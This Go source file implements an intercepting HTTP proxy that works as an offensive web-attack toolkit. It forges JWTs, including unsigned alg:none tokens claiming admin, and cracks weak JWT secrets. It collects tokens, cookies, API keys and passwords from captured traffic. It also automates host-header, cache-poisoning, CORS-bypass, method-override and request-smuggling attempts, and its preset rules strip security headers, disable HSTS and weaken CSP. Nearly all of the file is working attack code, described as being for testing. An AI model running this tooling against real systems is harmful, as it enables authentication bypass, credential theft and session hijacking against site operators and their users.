package trafficmod

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"sync"
	"time"
)

type RuleAction string

const (
	ActionReplace    RuleAction = "replace"
	ActionInject     RuleAction = "inject"
	ActionDrop       RuleAction = "drop"
	ActionDelay      RuleAction = "delay"
	ActionLog        RuleAction = "log"
	ActionRewrite    RuleAction = "rewrite"
	ActionModHeader  RuleAction = "modify_header"
	ActionForgeJWT   RuleAction = "forge_jwt"
	ActionReplay     RuleAction = "replay"
	ActionIntercept  RuleAction = "intercept"
)

type RuleTarget string

const (
	TargetRequest  RuleTarget = "request"
	TargetResponse RuleTarget = "response"
	TargetBoth     RuleTarget = "both"
)

type MatchType string

const (
	MatchExact    MatchType = "exact"
	MatchContains MatchType = "contains"
	MatchRegex    MatchType = "regex"
	MatchHeader   MatchType = "header"
	MatchStatus   MatchType = "status"
	MatchMethod   MatchType = "method"
	MatchPath     MatchType = "path"
	MatchBody     MatchType = "body"
)

type InterceptRule struct {
	ID          string     `json:"id"`
	Name        string     `json:"name"`
	Enabled     bool       `json:"enabled"`
	Priority    int        `json:"priority"`
	Target      RuleTarget `json:"target"`
	Match       RuleMatch  `json:"match"`
	Action      RuleAction `json:"action"`
	ActionData  ActionData `json:"action_data"`
	HitCount    int64      `json:"hit_count"`
	LastHit     time.Time  `json:"last_hit,omitempty"`
	Description string     `json:"description,omitempty"`
}

type RuleMatch struct {
	Type    MatchType `json:"type"`
	Value   string    `json:"value"`
	Negate  bool      `json:"negate"`
	Field   string    `json:"field,omitempty"`
}

type ActionData struct {
	Find       string            `json:"find,omitempty"`
	Replace    string            `json:"replace,omitempty"`
	Header     string            `json:"header,omitempty"`
	Value      string            `json:"value,omitempty"`
	Body       string            `json:"body,omitempty"`
	DelayMS    int               `json:"delay_ms,omitempty"`
	StatusCode int               `json:"status_code,omitempty"`
	JWTClaims  map[string]string `json:"jwt_claims,omitempty"`
	JWTSecret  string            `json:"jwt_secret,omitempty"`
	JWTAlgo    string            `json:"jwt_algo,omitempty"`
	Inject     map[string]string `json:"inject,omitempty"`
}

type InterceptedRequest struct {
	ID        string            `json:"id"`
	Method    string            `json:"method"`
	URL       string            `json:"url"`
	Headers   map[string]string `json:"headers"`
	Body      []byte            `json:"body"`
	Timestamp time.Time         `json:"timestamp"`
}

type InterceptedResponse struct {
	ID         string            `json:"id"`
	StatusCode int               `json:"status_code"`
	Headers    map[string]string `json:"headers"`
	Body       []byte            `json:"body"`
	Duration   time.Duration     `json:"duration"`
	Timestamp  time.Time         `json:"timestamp"`
}

type SessionInfo struct {
	ID           string            `json:"id"`
	Tokens       map[string]string `json:"tokens"`
	Cookies      map[string]string `json:"cookies"`
	FirstSeen    time.Time         `json:"first_seen"`
	LastSeen     time.Time         `json:"last_seen"`
	RequestCount int               `json:"request_count"`
	UserAgent    string            `json:"user_agent"`
	IP           string            `json:"ip"`
	AuthType     string            `json:"auth_type"`
}

type TrafficEntry struct {
	Request     InterceptedRequest  `json:"request"`
	Response    InterceptedResponse `json:"response"`
	RulesApplied []string           `json:"rules_applied"`
	Modified    bool                `json:"modified"`
	Timestamp   time.Time           `json:"timestamp"`
}

type TrafficStats struct {
	TotalRequests    int64              `json:"total_requests"`
	TotalIntercepted int64             `json:"total_intercepted"`
	TotalModified    int64             `json:"total_modified"`
	ByMethod         map[string]int64  `json:"by_method"`
	ByStatus         map[int]int64     `json:"by_status"`
	ByHost           map[string]int64  `json:"by_host"`
	ActiveSessions   int               `json:"active_sessions"`
	AvgResponseTime  time.Duration     `json:"avg_response_time"`
}

type TrafficProxy struct {
	mu       sync.RWMutex
	rules    []InterceptRule
	history  []TrafficEntry
	sessions map[string]*SessionInfo
	stats    TrafficStats
	client   *http.Client
	maxHist  int
}

func NewTrafficProxy() *TrafficProxy {
	return &TrafficProxy{
		rules:    make([]InterceptRule, 0),
		history:  make([]TrafficEntry, 0),
		sessions: make(map[string]*SessionInfo),
		stats: TrafficStats{
			ByMethod: make(map[string]int64),
			ByStatus: make(map[int]int64),
			ByHost:   make(map[string]int64),
		},
		client:  &http.Client{Timeout: 30 * time.Second},
		maxHist: 10000,
	}
}

func (p *TrafficProxy) AddRule(rule InterceptRule) {
	p.mu.Lock()
	defer p.mu.Unlock()
	rule.Enabled = true
	p.rules = append(p.rules, rule)
	p.sortRules()
}

func (p *TrafficProxy) RemoveRule(id string) bool {
	p.mu.Lock()
	defer p.mu.Unlock()
	for i, r := range p.rules {
		if r.ID == id {
			p.rules = append(p.rules[:i], p.rules[i+1:]...)
			return true
		}
	}
	return false
}

func (p *TrafficProxy) ToggleRule(id string) bool {
	p.mu.Lock()
	defer p.mu.Unlock()
	for i, r := range p.rules {
		if r.ID == id {
			p.rules[i].Enabled = !r.Enabled
			return true
		}
	}
	return false
}

func (p *TrafficProxy) GetRules() []InterceptRule {
	p.mu.RLock()
	defer p.mu.RUnlock()
	out := make([]InterceptRule, len(p.rules))
	copy(out, p.rules)
	return out
}

func (p *TrafficProxy) sortRules() {
	for i := 1; i < len(p.rules); i++ {
		key := p.rules[i]
		j := i - 1
		for j >= 0 && p.rules[j].Priority < key.Priority {
			p.rules[j+1] = p.rules[j]
			j--
		}
		p.rules[j+1] = key
	}
}

func (p *TrafficProxy) Intercept(req *http.Request) (*http.Response, error) {
	p.mu.Lock()
	p.stats.TotalRequests++
	p.stats.ByMethod[req.Method]++
	if req.URL != nil {
		p.stats.ByHost[req.URL.Host]++
	}
	p.mu.Unlock()

	var bodyBytes []byte
	if req.Body != nil {
		bodyBytes, _ = io.ReadAll(req.Body)
		req.Body = io.NopCloser(bytes.NewReader(bodyBytes))
	}

	iReq := InterceptedRequest{
		ID:        fmt.Sprintf("req-%d", time.Now().UnixNano()),
		Method:    req.Method,
		URL:       req.URL.String(),
		Headers:   flatHeaders(req.Header),
		Body:      bodyBytes,
		Timestamp: time.Now(),
	}

	p.trackSession(req)

	modifiedReq, appliedRules := p.applyRequestRules(req, bodyBytes)

	start := time.Now()
	resp, err := p.client.Do(modifiedReq)
	duration := time.Since(start)
	if err != nil {
		return nil, fmt.Errorf("proxy request: %w", err)
	}

	respBody, _ := io.ReadAll(resp.Body)
	resp.Body.Close()

	iResp := InterceptedResponse{
		ID:         fmt.Sprintf("resp-%d", time.Now().UnixNano()),
		StatusCode: resp.StatusCode,
		Headers:    flatHeaders(resp.Header),
		Body:       respBody,
		Duration:   duration,
		Timestamp:  time.Now(),
	}

	modifiedBody, respRules := p.applyResponseRules(resp, respBody)
	appliedRules = append(appliedRules, respRules...)

	resp.Body = io.NopCloser(bytes.NewReader(modifiedBody))
	resp.ContentLength = int64(len(modifiedBody))

	p.mu.Lock()
	p.stats.TotalIntercepted++
	p.stats.ByStatus[resp.StatusCode]++
	if len(appliedRules) > 0 {
		p.stats.TotalModified++
	}

	entry := TrafficEntry{
		Request:      iReq,
		Response:     iResp,
		RulesApplied: appliedRules,
		Modified:     len(appliedRules) > 0,
		Timestamp:    time.Now(),
	}
	if len(p.history) >= p.maxHist {
		p.history = p.history[1:]
	}
	p.history = append(p.history, entry)
	p.mu.Unlock()

	return resp, nil
}

func (p *TrafficProxy) applyRequestRules(req *http.Request, body []byte) (*http.Request, []string) {
	applied := make([]string, 0)

	p.mu.RLock()
	rules := make([]InterceptRule, len(p.rules))
	copy(rules, p.rules)
	p.mu.RUnlock()

	for _, rule := range rules {
		if !rule.Enabled {
			continue
		}
		if rule.Target != TargetRequest && rule.Target != TargetBoth {
			continue
		}
		if !p.matchRule(rule.Match, req.Method, req.URL.String(), flatHeaders(req.Header), string(body), 0) {
			continue
		}

		switch rule.Action {
		case ActionModHeader:
			if rule.ActionData.Header != "" {
				req.Header.Set(rule.ActionData.Header, rule.ActionData.Value)
			}
		case ActionReplace:
			if rule.ActionData.Find != "" && rule.ActionData.Replace != "" {
				newBody := strings.ReplaceAll(string(body), rule.ActionData.Find, rule.ActionData.Replace)
				body = []byte(newBody)
				req.Body = io.NopCloser(bytes.NewReader(body))
				req.ContentLength = int64(len(body))
			}
		case ActionRewrite:
			if rule.ActionData.Value != "" {
				newURL, err := url.Parse(rule.ActionData.Value)
				if err == nil {
					req.URL = newURL
				}
			}
		case ActionForgeJWT:
			token := p.forgeJWT(rule.ActionData)
			if token != "" {
				req.Header.Set("Authorization", "Bearer "+token)
			}
		case ActionDelay:
			if rule.ActionData.DelayMS > 0 {
				time.Sleep(time.Duration(rule.ActionData.DelayMS) * time.Millisecond)
			}
		case ActionDrop:
			continue
		case ActionInject:
			for k, v := range rule.ActionData.Inject {
				req.Header.Set(k, v)
			}
		}

		applied = append(applied, rule.ID)
		p.mu.Lock()
		for i := range p.rules {
			if p.rules[i].ID == rule.ID {
				p.rules[i].HitCount++
				p.rules[i].LastHit = time.Now()
				break
			}
		}
		p.mu.Unlock()
	}

	return req, applied
}

func (p *TrafficProxy) applyResponseRules(resp *http.Response, body []byte) ([]byte, []string) {
	applied := make([]string, 0)

	p.mu.RLock()
	rules := make([]InterceptRule, len(p.rules))
	copy(rules, p.rules)
	p.mu.RUnlock()

	for _, rule := range rules {
		if !rule.Enabled {
			continue
		}
		if rule.Target != TargetResponse && rule.Target != TargetBoth {
			continue
		}
		if !p.matchRule(rule.Match, "", "", flatHeaders(resp.Header), string(body), resp.StatusCode) {
			continue
		}

		switch rule.Action {
		case ActionReplace:
			if rule.ActionData.Find != "" {
				body = []byte(strings.ReplaceAll(string(body), rule.ActionData.Find, rule.ActionData.Replace))
			}
		case ActionModHeader:
			if rule.ActionData.Header != "" {
				resp.Header.Set(rule.ActionData.Header, rule.ActionData.Value)
			}
		case ActionInject:
			if rule.ActionData.Body != "" {
				body = append(body, []byte(rule.ActionData.Body)...)
			}
		case ActionLog:
			// logged via history
		}

		applied = append(applied, rule.ID)
		p.mu.Lock()
		for i := range p.rules {
			if p.rules[i].ID == rule.ID {
				p.rules[i].HitCount++
				p.rules[i].LastHit = time.Now()
				break
			}
		}
		p.mu.Unlock()
	}

	return body, applied
}

func (p *TrafficProxy) matchRule(match RuleMatch, method, reqURL string, headers map[string]string, body string, status int) bool {
	matched := false

	switch match.Type {
	case MatchExact:
		matched = reqURL == match.Value || body == match.Value
	case MatchContains:
		matched = strings.Contains(reqURL, match.Value) || strings.Contains(body, match.Value)
	case MatchRegex:
		if re, err := regexp.Compile(match.Value); err == nil {
			matched = re.MatchString(reqURL) || re.MatchString(body)
		}
	case MatchHeader:
		if match.Field != "" {
			val, ok := headers[match.Field]
			if ok {
				matched = strings.Contains(val, match.Value)
			}
		}
	case MatchStatus:
		matched = fmt.Sprintf("%d", status) == match.Value
	case MatchMethod:
		matched = strings.EqualFold(method, match.Value)
	case MatchPath:
		if u, err := url.Parse(reqURL); err == nil {
			matched = strings.Contains(u.Path, match.Value)
		}
	case MatchBody:
		matched = strings.Contains(body, match.Value)
	}

	if match.Negate {
		matched = !matched
	}
	return matched
}

func (p *TrafficProxy) forgeJWT(data ActionData) string {
	header := map[string]string{"alg": "HS256", "typ": "JWT"}
	if data.JWTAlgo != "" {
		header["alg"] = data.JWTAlgo
	}

	if header["alg"] == "none" {
		headerJSON, _ := json.Marshal(header)
		claimsJSON, _ := json.Marshal(data.JWTClaims)
		headerB64 := base64.RawURLEncoding.EncodeToString(headerJSON)
		claimsB64 := base64.RawURLEncoding.EncodeToString(claimsJSON)
		return headerB64 + "." + claimsB64 + "."
	}

	headerJSON, _ := json.Marshal(header)
	claims := make(map[string]interface{})
	for k, v := range data.JWTClaims {
		claims[k] = v
	}
	if _, ok := claims["iat"]; !ok {
		claims["iat"] = time.Now().Unix()
	}
	if _, ok := claims["exp"]; !ok {
		claims["exp"] = time.Now().Add(24 * time.Hour).Unix()
	}
	claimsJSON, _ := json.Marshal(claims)

	headerB64 := base64.RawURLEncoding.EncodeToString(headerJSON)
	claimsB64 := base64.RawURLEncoding.EncodeToString(claimsJSON)
	signingInput := headerB64 + "." + claimsB64

	secret := data.JWTSecret
	if secret == "" {
		secret = "secret"
	}
	mac := hmac.New(sha256.New, []byte(secret))
	mac.Write([]byte(signingInput))
	sig := base64.RawURLEncoding.EncodeToString(mac.Sum(nil))

	return signingInput + "." + sig
}

func (p *TrafficProxy) trackSession(req *http.Request) {
	sessionID := ""
	authType := ""

	if cookie := req.Header.Get("Cookie"); cookie != "" {
		for _, part := range strings.Split(cookie, ";") {
			part = strings.TrimSpace(part)
			kv := strings.SplitN(part, "=", 2)
			if len(kv) == 2 {
				lower := strings.ToLower(kv[0])
				if strings.Contains(lower, "session") || strings.Contains(lower, "sid") || strings.Contains(lower, "token") {
					sessionID = kv[1]
					authType = "cookie"
					break
				}
			}
		}
	}

	if sessionID == "" {
		if auth := req.Header.Get("Authorization"); auth != "" {
			if strings.HasPrefix(strings.ToLower(auth), "bearer ") {
				sessionID = auth[7:]
				authType = "bearer"
			} else if strings.HasPrefix(strings.ToLower(auth), "basic ") {
				sessionID = auth[6:]
				authType = "basic"
			}
		}
	}

	if sessionID == "" {
		if apiKey := req.Header.Get("X-API-Key"); apiKey != "" {
			sessionID = apiKey
			authType = "api_key"
		}
	}

	if sessionID == "" {
		return
	}

	short := sessionID
	if len(short) > 32 {
		short = short[:32]
	}

	p.mu.Lock()
	defer p.mu.Unlock()

	sess, exists := p.sessions[short]
	if !exists {
		sess = &SessionInfo{
			ID:        short,
			Tokens:    make(map[string]string),
			Cookies:   make(map[string]string),
			FirstSeen: time.Now(),
			AuthType:  authType,
		}
		p.sessions[short] = sess
	}

	sess.LastSeen = time.Now()
	sess.RequestCount++
	sess.UserAgent = req.Header.Get("User-Agent")
	if req.RemoteAddr != "" {
		sess.IP = req.RemoteAddr
	}

	if authType == "bearer" || authType == "api_key" {
		sess.Tokens[authType] = sessionID
	}
	if authType == "cookie" {
		sess.Cookies["session"] = sessionID
	}
}

func (p *TrafficProxy) AnalyzeSessions() []SessionInfo {
	p.mu.RLock()
	defer p.mu.RUnlock()

	sessions := make([]SessionInfo, 0, len(p.sessions))
	for _, s := range p.sessions {
		sessions = append(sessions, *s)
	}
	return sessions
}

func (p *TrafficProxy) ExtractTokens() map[string][]string {
	p.mu.RLock()
	defer p.mu.RUnlock()

	tokens := make(map[string][]string)
	for _, entry := range p.history {
		if auth := entry.Request.Headers["Authorization"]; auth != "" {
			tokens["authorization"] = appendUnique(tokens["authorization"], auth)
		}
		if cookie := entry.Request.Headers["Cookie"]; cookie != "" {
			tokens["cookies"] = appendUnique(tokens["cookies"], cookie)
		}
		if apiKey := entry.Request.Headers["X-Api-Key"]; apiKey != "" {
			tokens["api_keys"] = appendUnique(tokens["api_keys"], apiKey)
		}
		for k, v := range entry.Response.Headers {
			lower := strings.ToLower(k)
			if strings.Contains(lower, "token") || strings.Contains(lower, "auth") || strings.Contains(lower, "session") {
				tokens["response_"+lower] = appendUnique(tokens["response_"+lower], v)
			}
		}
		if strings.Contains(entry.Request.Headers["Content-Type"], "json") {
			bodyStr := string(entry.Request.Body)
			tokenPatterns := []string{
				`"token"\s*:\s*"([^"]+)"`,
				`"access_token"\s*:\s*"([^"]+)"`,
				`"refresh_token"\s*:\s*"([^"]+)"`,
				`"api_key"\s*:\s*"([^"]+)"`,
				`"password"\s*:\s*"([^"]+)"`,
				`"secret"\s*:\s*"([^"]+)"`,
			}
			for _, pat := range tokenPatterns {
				re := regexp.MustCompile(pat)
				matches := re.FindAllStringSubmatch(bodyStr, -1)
				for _, m := range matches {
					if len(m) > 1 {
						tokens["body_secrets"] = appendUnique(tokens["body_secrets"], m[1])
					}
				}
			}
		}
	}
	return tokens
}

func (p *TrafficProxy) AnalyzeJWT(token string) map[string]interface{} {
	result := make(map[string]interface{})

	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		result["error"] = "invalid JWT format"
		return result
	}

	headerBytes, err := base64.RawURLEncoding.DecodeString(parts[0])
	if err != nil {
		result["error"] = "invalid header encoding"
		return result
	}
	var header map[string]interface{}
	if err := json.Unmarshal(headerBytes, &header); err != nil {
		result["error"] = "invalid header JSON"
		return result
	}
	result["header"] = header

	claimsBytes, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		result["error"] = "invalid claims encoding"
		return result
	}
	var claims map[string]interface{}
	if err := json.Unmarshal(claimsBytes, &claims); err != nil {
		result["error"] = "invalid claims JSON"
		return result
	}
	result["claims"] = claims

	vulns := make([]string, 0)

	if alg, ok := header["alg"].(string); ok {
		if alg == "none" || alg == "None" || alg == "NONE" {
			vulns = append(vulns, "CRITICAL: Algorithm 'none' — token not signed")
		}
		if alg == "HS256" {
			vulns = append(vulns, "INFO: HS256 — test for weak/known secrets")
		}
	}

	if exp, ok := claims["exp"].(float64); ok {
		expTime := time.Unix(int64(exp), 0)
		if expTime.Before(time.Now()) {
			vulns = append(vulns, fmt.Sprintf("WARNING: Token expired at %s", expTime.Format(time.RFC3339)))
		}
		if expTime.After(time.Now().Add(365 * 24 * time.Hour)) {
			vulns = append(vulns, "WARNING: Token expiry > 1 year")
		}
	} else {
		vulns = append(vulns, "WARNING: No expiry (exp) claim — token never expires")
	}

	if _, ok := claims["jti"]; !ok {
		vulns = append(vulns, "INFO: No JTI claim — replay attacks possible")
	}

	if sub, ok := claims["sub"].(string); ok {
		if strings.Contains(strings.ToLower(sub), "admin") {
			vulns = append(vulns, "INFO: Subject contains 'admin' — test privilege escalation")
		}
	}
	if role, ok := claims["role"].(string); ok {
		vulns = append(vulns, fmt.Sprintf("INFO: Role claim present: %s — test role manipulation", role))
	}

	if len(parts) == 3 && parts[2] == "" {
		vulns = append(vulns, "CRITICAL: Empty signature — no integrity verification")
	}

	result["vulnerabilities"] = vulns

	weakSecrets := []string{
		"secret", "password", "123456", "key", "test",
		"jwt_secret", "my_secret", "supersecret",
	}
	for _, secret := range weakSecrets {
		signingInput := parts[0] + "." + parts[1]
		mac := hmac.New(sha256.New, []byte(secret))
		mac.Write([]byte(signingInput))
		expectedSig := base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
		if len(parts) == 3 && expectedSig == parts[2] {
			result["cracked_secret"] = secret
			vulns = append(vulns, fmt.Sprintf("CRITICAL: JWT signed with weak secret: '%s'", secret))
			result["vulnerabilities"] = vulns
			break
		}
	}

	return result
}

func (p *TrafficProxy) TokenReplay(token, targetURL string) (*http.Response, error) {
	req, err := http.NewRequest("GET", targetURL, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Authorization", "Bearer "+token)
	return p.Intercept(req)
}

func (p *TrafficProxy) ParameterTamper(reqURL string, params map[string]string) (*http.Response, error) {
	u, err := url.Parse(reqURL)
	if err != nil {
		return nil, err
	}
	q := u.Query()
	for k, v := range params {
		q.Set(k, v)
	}
	u.RawQuery = q.Encode()

	req, err := http.NewRequest("GET", u.String(), nil)
	if err != nil {
		return nil, err
	}
	return p.Intercept(req)
}

func (p *TrafficProxy) CookieTamper(reqURL string, cookies map[string]string) (*http.Response, error) {
	req, err := http.NewRequest("GET", reqURL, nil)
	if err != nil {
		return nil, err
	}
	parts := make([]string, 0, len(cookies))
	for k, v := range cookies {
		parts = append(parts, k+"="+v)
	}
	req.Header.Set("Cookie", strings.Join(parts, "; "))
	return p.Intercept(req)
}

func (p *TrafficProxy) MethodOverride(reqURL, originalMethod, overrideMethod string) (*http.Response, error) {
	req, err := http.NewRequest(originalMethod, reqURL, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-HTTP-Method-Override", overrideMethod)
	req.Header.Set("X-Method-Override", overrideMethod)
	req.Header.Set("X-HTTP-Method", overrideMethod)
	return p.Intercept(req)
}

func (p *TrafficProxy) HeaderInjection(reqURL string, headers map[string]string) (*http.Response, error) {
	req, err := http.NewRequest("GET", reqURL, nil)
	if err != nil {
		return nil, err
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	return p.Intercept(req)
}

func (p *TrafficProxy) HostHeaderAttack(reqURL string) ([]*http.Response, error) {
	hosts := []string{
		"evil.com", "localhost", "127.0.0.1",
		"[::1]", "evil.com:80", "evil.com:443",
	}
	responses := make([]*http.Response, 0, len(hosts))
	for _, host := range hosts {
		req, err := http.NewRequest("GET", reqURL, nil)
		if err != nil {
			continue
		}
		req.Host = host
		req.Header.Set("X-Forwarded-Host", host)
		req.Header.Set("X-Host", host)
		resp, err := p.Intercept(req)
		if err != nil {
			continue
		}
		responses = append(responses, resp)
	}
	return responses, nil
}

func (p *TrafficProxy) CachePoison(reqURL string) ([]*http.Response, error) {
	poisonHeaders := []map[string]string{
		{"X-Forwarded-Host": "evil.com"},
		{"X-Original-URL": "/admin"},
		{"X-Rewrite-URL": "/admin"},
		{"X-Forwarded-Scheme": "nothttps"},
		{"X-Forwarded-Proto": "nothttps"},
		{"X-Custom-IP-Authorization": "127.0.0.1"},
		{"X-Forwarded-Port": "4443"},
	}
	responses := make([]*http.Response, 0, len(poisonHeaders))
	for _, hdrs := range poisonHeaders {
		req, err := http.NewRequest("GET", reqURL, nil)
		if err != nil {
			continue
		}
		for k, v := range hdrs {
			req.Header.Set(k, v)
		}
		resp, err := p.Intercept(req)
		if err != nil {
			continue
		}
		responses = append(responses, resp)
	}
	return responses, nil
}

func (p *TrafficProxy) RequestSmuggling(reqURL string) []SmuggleAttempt {
	attempts := []SmuggleAttempt{
		{
			Name:        "CL-TE",
			Description: "Content-Length takes precedence over Transfer-Encoding",
			Headers: map[string]string{
				"Content-Length":    "13",
				"Transfer-Encoding": "chunked",
			},
			Body: "0\r\n\r\nSMUGGLED",
		},
		{
			Name:        "TE-CL",
			Description: "Transfer-Encoding takes precedence over Content-Length",
			Headers: map[string]string{
				"Content-Length":    "3",
				"Transfer-Encoding": "chunked",
			},
			Body: "8\r\nSMUGGLED\r\n0\r\n\r\n",
		},
		{
			Name:        "TE-TE obfuscation",
			Description: "Obfuscated Transfer-Encoding header",
			Headers: map[string]string{
				"Transfer-Encoding":  "chunked",
				"Transfer-encoding":  "identity",
			},
			Body: "0\r\n\r\n",
		},
		{
			Name:        "CL-CL",
			Description: "Duplicate Content-Length headers",
			Headers: map[string]string{
				"Content-Length": "0",
			},
			Body: "SMUGGLED",
		},
	}
	return attempts
}

type SmuggleAttempt struct {
	Name        string            `json:"name"`
	Description string            `json:"description"`
	Headers     map[string]string `json:"headers"`
	Body        string            `json:"body"`
	Vulnerable  bool              `json:"vulnerable"`
}

func (p *TrafficProxy) CorsBypass(reqURL string) []CORSResult {
	origins := []string{
		"https://evil.com",
		"null",
		"https://evil.com.target.com",
		"https://target.com.evil.com",
		"https://target.com%60.evil.com",
		"https://targetxcom",
	}
	results := make([]CORSResult, 0, len(origins))
	for _, origin := range origins {
		req, err := http.NewRequest("OPTIONS", reqURL, nil)
		if err != nil {
			continue
		}
		req.Header.Set("Origin", origin)
		req.Header.Set("Access-Control-Request-Method", "GET")

		resp, err := p.client.Do(req)
		if err != nil {
			continue
		}
		resp.Body.Close()

		result := CORSResult{
			Origin:            origin,
			AllowOrigin:       resp.Header.Get("Access-Control-Allow-Origin"),
			AllowCredentials:  resp.Header.Get("Access-Control-Allow-Credentials"),
			AllowMethods:      resp.Header.Get("Access-Control-Allow-Methods"),
			AllowHeaders:      resp.Header.Get("Access-Control-Allow-Headers"),
		}
		if result.AllowOrigin == origin || result.AllowOrigin == "*" {
			result.Vulnerable = true
			if result.AllowCredentials == "true" {
				result.Severity = "critical"
			} else {
				result.Severity = "high"
			}
		}
		results = append(results, result)
	}
	return results
}

type CORSResult struct {
	Origin           string `json:"origin"`
	AllowOrigin      string `json:"allow_origin"`
	AllowCredentials string `json:"allow_credentials"`
	AllowMethods     string `json:"allow_methods"`
	AllowHeaders     string `json:"allow_headers"`
	Vulnerable       bool   `json:"vulnerable"`
	Severity         string `json:"severity,omitempty"`
}

func (p *TrafficProxy) GetHistory(limit int) []TrafficEntry {
	p.mu.RLock()
	defer p.mu.RUnlock()
	if limit <= 0 || limit > len(p.history) {
		limit = len(p.history)
	}
	start := len(p.history) - limit
	out := make([]TrafficEntry, limit)
	copy(out, p.history[start:])
	return out
}

func (p *TrafficProxy) SearchHistory(pattern string) []TrafficEntry {
	p.mu.RLock()
	defer p.mu.RUnlock()

	re, err := regexp.Compile(pattern)
	if err != nil {
		return nil
	}

	results := make([]TrafficEntry, 0)
	for _, entry := range p.history {
		if re.MatchString(entry.Request.URL) ||
			re.MatchString(string(entry.Request.Body)) ||
			re.MatchString(string(entry.Response.Body)) {
			results = append(results, entry)
		}
	}
	return results
}

func (p *TrafficProxy) GetStats() TrafficStats {
	p.mu.RLock()
	defer p.mu.RUnlock()

	stats := p.stats
	stats.ActiveSessions = len(p.sessions)
	stats.ByMethod = copyMapStringInt64(p.stats.ByMethod)
	stats.ByStatus = copyMapIntInt64(p.stats.ByStatus)
	stats.ByHost = copyMapStringInt64(p.stats.ByHost)
	return stats
}

func (p *TrafficProxy) PresetRules() []InterceptRule {
	return []InterceptRule{
		{
			ID: "preset-remove-security-headers", Name: "Remove Security Headers",
			Target: TargetResponse, Action: ActionModHeader, Priority: 100,
			Match:    RuleMatch{Type: MatchContains, Value: ""},
			ActionData: ActionData{Header: "X-Frame-Options", Value: ""},
			Description: "Remove X-Frame-Options to test clickjacking",
		},
		{
			ID: "preset-downgrade-https", Name: "Downgrade HTTPS",
			Target: TargetResponse, Action: ActionModHeader, Priority: 90,
			Match:    RuleMatch{Type: MatchHeader, Field: "Strict-Transport-Security", Value: ""},
			ActionData: ActionData{Header: "Strict-Transport-Security", Value: "max-age=0"},
			Description: "Disable HSTS for SSL stripping tests",
		},
		{
			ID: "preset-bypass-csp", Name: "Weaken CSP",
			Target: TargetResponse, Action: ActionModHeader, Priority: 90,
			Match:    RuleMatch{Type: MatchHeader, Field: "Content-Security-Policy", Value: ""},
			ActionData: ActionData{Header: "Content-Security-Policy", Value: "default-src * 'unsafe-inline' 'unsafe-eval'"},
			Description: "Weaken Content-Security-Policy for XSS testing",
		},
		{
			ID: "preset-add-admin-header", Name: "Add Admin Header",
			Target: TargetRequest, Action: ActionInject, Priority: 80,
			Match:    RuleMatch{Type: MatchContains, Value: "/admin"},
			ActionData: ActionData{Inject: map[string]string{
				"X-Custom-IP-Authorization": "127.0.0.1",
				"X-Forwarded-For":           "127.0.0.1",
				"X-Original-IP":             "127.0.0.1",
			}},
			Description: "Inject admin bypass headers for /admin paths",
		},
		{
			ID: "preset-jwt-none", Name: "JWT None Algorithm",
			Target: TargetRequest, Action: ActionForgeJWT, Priority: 85,
			Match:    RuleMatch{Type: MatchHeader, Field: "Authorization", Value: "Bearer"},
			ActionData: ActionData{
				JWTAlgo:   "none",
				JWTClaims: map[string]string{"sub": "admin", "role": "admin"},
			},
			Description: "Replace JWT with alg:none token for auth bypass",
		},
		{
			ID: "preset-capture-creds", Name: "Capture Credentials",
			Target: TargetRequest, Action: ActionLog, Priority: 100,
			Match:    RuleMatch{Type: MatchBody, Value: "password"},
			Description: "Log requests containing credentials",
		},
		{
			ID: "preset-cors-inject", Name: "CORS Origin Inject",
			Target: TargetRequest, Action: ActionInject, Priority: 70,
			Match:    RuleMatch{Type: MatchContains, Value: ""},
			ActionData: ActionData{Inject: map[string]string{
				"Origin": "https://evil.com",
			}},
			Description: "Inject evil origin to test CORS configuration",
		},
		{
			ID: "preset-method-override", Name: "HTTP Method Override",
			Target: TargetRequest, Action: ActionInject, Priority: 60,
			Match:    RuleMatch{Type: MatchMethod, Value: "GET"},
			ActionData: ActionData{Inject: map[string]string{
				"X-HTTP-Method-Override": "DELETE",
				"X-Method-Override":      "DELETE",
			}},
			Description: "Override GET to DELETE via method override headers",
		},
	}
}

func flatHeaders(h http.Header) map[string]string {
	m := make(map[string]string, len(h))
	for k, vals := range h {
		m[k] = strings.Join(vals, ", ")
	}
	return m
}

func appendUnique(slice []string, val string) []string {
	for _, s := range slice {
		if s == val {
			return slice
		}
	}
	return append(slice, val)
}

func copyMapStringInt64(m map[string]int64) map[string]int64 {
	out := make(map[string]int64, len(m))
	for k, v := range m {
		out[k] = v
	}
	return out
}

func copyMapIntInt64(m map[int]int64) map[int]int64 {
	out := make(map[int]int64, len(m))
	for k, v := range m {
		out[k] = v
	}
	return out
}
